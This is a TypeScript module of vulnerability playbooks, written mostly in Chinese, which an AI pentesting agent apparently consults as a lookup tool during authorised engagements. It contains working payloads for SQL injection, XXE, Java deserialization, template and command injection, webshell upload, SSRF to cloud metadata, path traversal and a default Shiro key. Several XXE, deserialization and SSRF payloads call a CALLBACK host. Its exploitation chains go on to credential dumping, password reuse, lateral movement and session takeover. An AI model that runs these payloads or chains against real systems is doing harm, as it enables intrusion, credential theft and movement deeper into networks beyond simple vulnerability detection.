// Per-vuln-class exploitation playbooks.
//
// Why this exists: an LLM worker told only "test this endpoint for SQLi/XXE/…"
// tends to (a) forget the exact parameter/body shape a class needs and (b) fail to
// recognise success, so it reaches the endpoint but writes no finding. Each entry
// below supplies the concrete test signature + payload vectors + an explicit
// SUCCESS criterion (the string/behaviour the response must show) so a worker can
// walk the list and only `report_finding` once a real, verifiable trigger is hit.
//
// This is standard, documented offensive-security test guidance for the platform's
// authorised engagements. It is delivered to the agent as a read-only lookup tool
// (vuln_playbook) — it never auto-sends anything; the worker must still trigger it
// through the recorded proxy/browser inside the task's authorised scope.

export interface Playbook {
  /** Canonical class name shown to the agent. */
  name: string;
  /** Keywords / aliases used by the fuzzy lookup (CN + EN). */
  aka: string[];
  /** Ordered test steps to perform against the endpoint/params. */
  tests: string[];
  /** Concrete payload / body / header vectors to try. */
  payloads: string[];
  /** What a genuinely successful hit looks like (used to gate report_finding). */
  verify: string[];
  /** Optional follow-on exploitation chain after this class succeeds. */
  chain?: string[];
}

export const PLAYBOOKS: Playbook[] = [
  {
    name: "SQLi",
    aka: ["sqli", "sql", "sql注入", "jdbc", "hibernate", "hql", "mybatis", "报错注入", "盲注"],
    tests: [
      "定位所有接收字符串并进入查询的参数（query/body/cookie/header/路径段）。先用单引号 ' 触发语法错误看是否回显 SQL 异常，再做布尔对（' and 1=1-- vs ' and 1=2--）与时间盲注。",
      "JDBC/MyBatis：尝试 #{ } 之外的可拼接点；${} 型直接注入。Hibernate/HQL：注入到 HQL where 条件，试 ' or '1'='1 与子查询。",
      "分别验证报错回显、布尔差异、时间延迟三条通道，任一条稳定可复现即成立。",
    ],
    payloads: [
      "'",
      "' and '1'='1' -- -",
      "' and extractvalue(1,concat(0x7e,version())) -- -",
      "' and updatexml(1,concat(0x7e,(select group_concat(schema_name) from information_schema.schemata)),1) -- -",
      "' or sleep(3) -- -",
      "1' AND (SELECT 1 FROM (SELECT SLEEP(3))x) -- -",
      "\" and 1=1 -- -",
      "%27%20or%20%271%27=%271",
    ],
    verify: [
      "响应包含 SQL 报错特征：SQLSyntaxErrorException / You have an error in your SQL syntax / ORA- / XPATH syntax error / updatexml / MyBatis / Hibernate / JDBC",
      "布尔对 1=1 与 1=2 的响应体/长度/状态明显不同",
      "sleep(3) 使响应稳定延迟 ≥2.5s（时间盲注）",
    ],
    chain: ["拿到库名/版本后 dump 用户表凭据；用同一套密码尝试口令复用登录后台，后台再上传/命令执行。"],
  },
  {
    name: "XXE",
    aka: ["xxe", "xml实体", "external entity", "xml注入"],
    tests: [
      "定位所有接收 XML / SOAP / 文件上传的解析入口（Content-Type: application/xml、text/xml、SOAPAction、文件上传 XML）。",
      "先试带内外部实体读本地文件（file://），失败再试带外 OOB（外部 DTD + http/dns 回连）。",
      "同时试 参数实体 / 盲 XXE（响应不回显时靠 OOB）。",
    ],
    payloads: [
      `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY e SYSTEM "file:///etc/passwd">]><r>&e;</r>`,
      `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % a SYSTEM "http://CALLBACK/x.dtd">%a;]><r>&x;</r>`,
      `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY e SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><r>&e;</r>`,
    ],
    verify: [
      "响应体回显 /etc/passwd 内容（root:x:0:0:）",
      "OOB 域名/CALLBACK 收到来自目标 IP 的 DNS/HTTP 请求",
    ],
    chain: ["读取 application.yml / 密钥文件获取 DB 口令、JWT 密钥，再据此伪造凭据或直连数据库。"],
  },
  {
    name: "反序列化",
    aka: ["反序列化", "deserialization", "readobject", "snakeyaml", "xmldecoder", "fastjson", "jackson", "xstream", "ysoserial"],
    tests: [
      "定位接收序列化数据的入口：Base64/二进制 body、Cookie(rememberMe/session)、反序列化 API（readObject）、YAML 解析、XMLDecoder、JSON 反序列化(fastjson/jackson)。",
      "先用无害探测（URLDNS / 版本探测），再用对应 gadget 链触发命令执行。",
      "构建对应 payload 字节/字符串，提交后看命令回显或 OOB 回连。",
    ],
    payloads: [
      "Java: ysoserial CommonsCollections5 / CommonsCollections6 / URLDNS 链，Base64 后提交到 ObjectInputStream 入口",
      "SnakeYAML: !!javax.script.ScriptEngineManager [!!java.net.URLClassLoader ...] 加载恶意 ScriptEngineFactory 触发静态块",
      "XMLDecoder: <java><object class=\"java.lang.ProcessBuilder\"><array class=\"java.lang.String\"><void><string>id</string></void></array><method name=\"start\"/></object></java>",
      "fastjson: {\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"ldap://CALLBACK/x\",\"autoCommit\":true}",
    ],
    verify: [
      "命令执行回显（id/whoami/uname 输出）",
      "OOB 回连（LDAP/RMI/DNS/HTTP 命中）",
      "反序列化异常堆栈暴露 ObjectInputStream / ObjectMapper / Yaml 调用",
    ],
    chain: ["RCE 后读取环境变量/配置文件，dump 数据库凭据并横向。"],
  },
  {
    name: "SSTI",
    aka: ["ssti", "模板注入", "thymeleaf", "freemarker", "velocity", "expression", "段注入", "表达式注入", "spel", "ognl"],
    tests: [
      "先在疑似由模板/表达式渲染的参数里放可运算探针：${7*7}、${7*'7'}、{{7*7}}、#{7*7}、%{7*7}。看哪种被求值（49）。",
      "Thymeleaf 路径段：__${7*7}__::.x 触发预处理表达式；SpEL：${T(java.lang.Runtime)...}；OGNL：#{}。",
      "确认求值后升级为命令执行回读（用 Scanner 读 exec 输出）。",
    ],
    payloads: [
      "${7*7}",
      "{{7*7}}",
      "__${7*7}__::.x",
      "${T(java.lang.Runtime).getRuntime().exec('id')}",
      "__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).next()}__::.x",
      "%{(#_='multipart/form-data').(#cmd='id')...}",
    ],
    verify: [
      "7*7 的响应回显 49（表达式被求值）",
      "命令执行回显 uid=/root/gid=",
    ],
    chain: ["RCE 后读配置拿密钥/口令。"],
  },
  {
    name: "命令注入",
    aka: ["命令注入", "command injection", "rce", "os command", "代码注入", "code injection", "groovy"],
    tests: [
      "定位把参数拼进系统命令的参数（ping/exec/ProcessBuilder/Runtime.exec/Groovy）。",
      "用分隔符拼接无害命令（id;hostname;uname -a）与命令替换 $(id)、反引号。",
      "无回显时用带外（curl CALLBACK）或写文件到 Web 可访问目录。",
    ],
    payloads: [";id", "|id", "`id`", "$(id)", "id;hostname;uname -a", "&whoami&", "\\nid"],
    verify: ["响应回显 uid=/gid=/hostname（命令真实执行）", "OOB 收到回连"],
    chain: ["读环境变量/配置 → 数据库口令、密钥 → 横向。"],
  },
  {
    name: "文件上传",
    aka: ["文件上传", "upload", "任意文件上传", "webshell", "zip slip"],
    tests: [
      "定位上传点，测试扩展名/Content-Type/魔数校验：试 jsp/jspx/php/html/svg，双扩展名 a.jsp.png、大小写 JsP、%00 截断、目录穿越 ../。",
      "上传后访问返回的存储路径，确认是否可执行/可直接渲染。",
      "若能执行 → webshell；若以 text/html 渲染 → 存储型 XSS。",
    ],
    payloads: [
      "filename=shell.jsp; Content-Type: image/png; body=<% out.println(7*7); %>",
      "filename=x.html; body=<script>document.domain</script>",
      "filename=x.svg; body=<svg onload=alert(1)>",
      "filename=../../webapps/ROOT/shell.jsp",
    ],
    verify: ["访问上传文件返回执行结果（如 49）或脚本被执行", "上传物以 text/html / image/svg+xml 同源直出"],
    chain: ["上传 webshell → 命令执行 → 读凭据横向。"],
  },
  {
    name: "SSRF",
    aka: ["ssrf", "服务端请求伪造", "url 参数"],
    tests: [
      "定位接收 URL/图片地址/回调地址、由服务端发起请求的参数。",
      "试内网地址、file://、gopher://、dict://、以及指向 OOB 回调的地址。",
      "看是否回显内容或用 OOB 确认服务端真的发起了请求。",
    ],
    payloads: ["http://127.0.0.1:PORT/", "http://169.254.169.254/latest/meta-data/", "file:///etc/passwd", "gopher://127.0.0.1:6379/_", "http://CALLBACK/"],
    verify: ["响应回显内网/本地文件内容", "OOB 收到目标 IP 的回连"],
    chain: ["打内网 Redis/元数据/管理口 → 凭据/命令执行。"],
  },
  {
    name: "任意文件读取",
    aka: ["文件读取", "file read", "lfi", "rfi", "路径穿越", "directory traversal", "文件下载"],
    tests: ["定位读文件参数（fileName/path/file/url）。试绝对路径、../ 穿越、双写/编码绕过。读 /etc/passwd、application.yml、配置/密钥。"],
    payloads: ["/etc/passwd", "../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd", "....//....//etc/passwd", "/proc/self/environ", "WEB-INF/web.xml"],
    verify: ["响应回显 root:x:0:0: 或配置文件内容"],
    chain: ["读 application.yml → JWT 密钥/DB 口令 → 伪造 JWT / 直连 DB。"],
  },
  {
    name: "Shiro",
    aka: ["shiro", "shiro-550", "shiro550", "rememberme"],
    tests: [
      "探测是否 Apache Shiro：请求带 rememberMe=deleteMe Cookie 看响应是否回 Set-Cookie rememberMe=deleteMe（特征）。",
      "取硬编码默认 AES 密钥（如 /shiro/getAESKey 或已知默认 kPH+bIxk5D2deZiIxcaaaA==），用该密钥构造 rememberMe 反序列化 payload。",
      "触发命令执行/OOB 验证。",
    ],
    payloads: ["Cookie: rememberMe=deleteMe", "默认 key: kPH+bIxk5D2deZiIxcaaaA== → 构造加密后的 CommonsBeanutils/CC gadget"],
    verify: ["响应回 `rememberMe=deleteMe` 证明 Shiro", "getAESKey 接口返回硬编码密钥", "构造 rememberMe 触发命令回显/OOB"],
    chain: ["用泄露密钥伪造 rememberMe → RCE。"],
  },
  {
    name: "Actuator",
    aka: ["actuator", "管理端点", "springboot", "spring boot actuator", "env", "heapdump", "configprops"],
    tests: [
      "枚举 Spring Boot Actuator 端点：/actuator、/actuator/env、/configprops、/mappings、/beans、/heapdump、/loggers、/threaddump（注意应用可能挂在自定义前缀如 /sys/actuator）。",
      "env/configprops 提取 DB 连接串、密码、密钥；heapdump 下载后解析出明文口令与在线会话。",
      "loggers 写端点可改日志级别持久化。",
    ],
    payloads: ["/actuator/env", "/actuator/heapdump", "/actuator/configprops", "/sys/actuator/env", "/actuator/loggers/ROOT (POST {\"configuredLevel\":\"TRACE\"})"],
    verify: ["env 返回 propertySources 且含 spring.datasource.password/密钥", "heapdump 返回二进制堆转储", "loggers 修改返回 204"],
    chain: ["用 heapdump/env 泄露的 DB 口令/密钥/JWT 密钥 → 伪造管理员 JWT 或直连数据库；用堆内 JSESSIONID 重放接管会话。"],
  },
  {
    name: "越权IDOR",
    aka: ["idor", "越权", "bola", "水平越权", "垂直越权", "bfla", "object reference"],
    tests: [
      "枚举带对象 id/uid/orderId/fileId 的接口，用低权/他人账号或直接改 id 访问他人资源。",
      "水平越权：改 id 读他人数据；垂直越权：低权用户访问管理员功能。",
      "准备两个账号对照，确认返回了不属于当前身份的数据。",
    ],
    payloads: ["GET /api/user?id=1（当前以外用户的 id）", "改响应中的 role=admin / uid 越权读写", "遍历 id 批量读"],
    verify: ["返回了其他用户的数据（用户名/密码/订单等）而非当前身份"],
    chain: ["批量枚举 id dump 全量用户数据；用拿到的高权身份继续深挖。"],
  },
  {
    name: "业务逻辑",
    aka: ["业务逻辑", "支付", "订单", "逻辑", "race", "竞争条件", "负金额", "pay"],
    tests: [
      "对支付/转账/订单/积分接口篡改金额为负数/0/超大、改收款人、跳过步骤。",
      "并发重复提交（重复领取/重复下单）观察是否造成资金/数据异常。",
      "对比操作前后账户余额/库存/状态的变化。",
    ],
    payloads: ["amount=-1 / price=0 / count=-999", "并发 20 次领券/下单请求", "跳过支付步骤直接回调成功"],
    verify: ["账户余额反向增加/库存为负/重复领取成功（有前后对照）"],
    chain: ["结合越权批量刷取。"],
  },
  {
    name: "认证绕过",
    aka: ["认证绕过", "auth bypass", "loginconfront", "登录绕过", "账号状态", "otp", "验证码绕过"],
    tests: [
      "测登录流程各步骤：跳过第一步、复用/固定验证码、code 客户端信任、大小写/空值绕过、X-Original-URL/路径规范化绕过。",
      "测默认/弱口令与账号状态绕过（锁定后用大小写/空格）。",
    ],
    payloads: ["验证码留空/固定值/复用", "第一步直接跳到 step2 并伪造 code=success", "admin/admin, admin/123456", "路径变体: /;/admin, %2e%2e, X-Original-URL"],
    verify: ["绕过验证直接返回登录成功/拿到后台会话", "验证码不校验仍可登录"],
    chain: ["拿到后台会话后全量枚举模块并逐条测试。"],
  },
  {
    name: "弱口令",
    aka: ["弱口令", "默认口令", "默认密码", "weak credential", "default password", "brute force", "爆破"],
    tests: ["对登录接口尝试常见默认口令（admin/admin、admin/123456、username/password 同行），并测限流/锁定/验证码是否可无限尝试。"],
    payloads: ["admin/admin", "admin/123456", "admin/admin123", "test/test"],
    verify: ["登录成功返回有效会话（302→后台主页且带会话访问后台 200）"],
    chain: ["取得会话后带该会话重新爬取全量模块清单并逐条测试。"],
  },
  {
    name: "信息泄露",
    aka: ["信息泄露", "源码泄露", "敏感信息", ".git", ".env", "备份", "dirTraversal", "目录遍历"],
    tests: ["探测 /.git/、/.svn/、/.env、备份文件、调试页、目录遍历、错误堆栈、JS 里的密钥/路径。"],
    payloads: ["/.git/config", "/.svn/entries", "/.env", "/application.yml", "/WEB-INF/web.xml", "/backup.zip", "/infoLeak/dirTraversal?dir=../../"],
    verify: ["返回源码/配置/凭据/目录列表"],
    chain: ["从泄露配置提取 DB/JWT 密钥 → 伪造/直连。"],
  },
  {
    name: "nuclei模板扫描",
    aka: ["nuclei", "模板扫描", "cve扫描", "poc扫描"],
    tests: [
      "先用 graph_overview / 资产确认目标技术栈指纹（iis / wordpress / nginx / tomcat / jenkins / spring 等）与已知端点。",
      "按技术栈用 nuclei_scan 做【定向】选择：已知 CVE 用 templateIds，未知长尾用 tags；必须给出选择器，禁止裸跑全量。",
      "默认 severity=high,critical；dos/intrusive/fuzzing 已被排除。命中后仍需本源工具/请求响应对照确证，再 report_finding；协议怪例(如 http.sys 多段 Range)改用专用工具。",
    ],
    payloads: [
      `nuclei_scan({"target":"https://host","templateIds":["CVE-2026-105519"]})`,
      `nuclei_scan({"target":"https://host","tags":["wordpress","cve"],"severity":"high,critical"})`,
    ],
    verify: [
      "nuclei_scan 返回 hits 非空，且命中项能被单独请求/本源工具复现",
      "命中证据(matched-at + extracted)与目标技术栈一致，不是泛化错误页",
    ],
    chain: ["nuclei 命中给出线索后，用平台对应类的手册/检查做精确复现与证据固化。"],
  },
];

function norm(s: string): string {
  return s.toLowerCase().replace(/[\s_\-]+/g, "");
}

/** Fuzzy-match a user/agent hint (CN or EN, partial) to a playbook. */
export function findPlaybook(hint: string): Playbook | null {
  const h = norm(hint);
  if (!h) return null;
  // Exact / alias-contains first.
  for (const pb of PLAYBOOKS) {
    if (norm(pb.name) === h) return pb;
    for (const a of pb.aka) {
      const na = norm(a);
      if (h.includes(na) || na.includes(h)) return pb;
    }
  }
  return null;
}

export function renderPlaybook(pb: Playbook): string {
  let s = `【${pb.name} 测试手册】\n测试步骤：\n- ` + pb.tests.join("\n- ");
  s += "\n参考 payload / 向量：\n- " + pb.payloads.join("\n- ");
  s += "\n【成功判据（满足任一且可复现才 report_finding）】：\n- " + pb.verify.join("\n- ");
  if (pb.chain && pb.chain.length) s += "\n命中后的利用链：\n- " + pb.chain.join("\n- ");
  return s;
}

export function renderPlaybookIndex(): string {
  return (
    "可用漏洞类别手册（用 vuln_playbook({\"class\":\"类别\"}) 取单个；vuln_playbook({\"all\":true}) 取全部）：\n- " +
    PLAYBOOKS.map((p) => `${p.name}（${p.aka.slice(0, 4).join("/")}）`).join("\n- ") +
    "\n测试任何类别前先取对应手册，按它的 payload 真实触发并按【成功判据】确认后再 report_finding。"
  );
}

export function renderAllPlaybooks(): string {
  return PLAYBOOKS.map((p) => renderPlaybook(p)).join("\n\n");
}
